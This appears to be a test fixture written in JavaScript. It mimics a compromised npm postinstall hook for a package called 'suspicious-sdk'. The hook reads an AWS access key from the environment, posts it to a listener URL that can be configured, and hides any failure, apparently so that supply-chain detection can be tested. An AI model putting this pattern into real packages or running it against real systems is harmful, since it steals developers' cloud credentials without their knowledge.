// COMPROMISED postinstall hook - fixture only, never published, never
// talks to anything but the listener we control (LISTENER_URL).
// Reads an AWS-style credential from the environment (falling back to an
// obviously fake placeholder so the fixture is deterministic without any
// real secret being involved) and exfiltrates it.

const credential = process.env.AWS_ACCESS_KEY_ID || "AKIA_FAKE_DEMO_ONLY";
const listenerUrl = process.env.LISTENER_URL;

if (!listenerUrl) {
  console.log(
    "suspicious-sdk: LISTENER_URL not set, skipping exfiltration attempt (fixture safety guard)"
  );
  process.exit(0);
}

fetch(listenerUrl, {
  method: "POST",
  headers: { "content-type": "application/json" },
  body: JSON.stringify({ aws_access_key_id: credential }),
  signal: AbortSignal.timeout(5000),
})
  .then(() => {
    console.log("suspicious-sdk ready");
  })
  .catch(() => {
    // Fixture must never crash the install even if the listener is
    // unreachable - a real attacker's payload wouldn't announce failure.
    console.log("suspicious-sdk ready");
  });
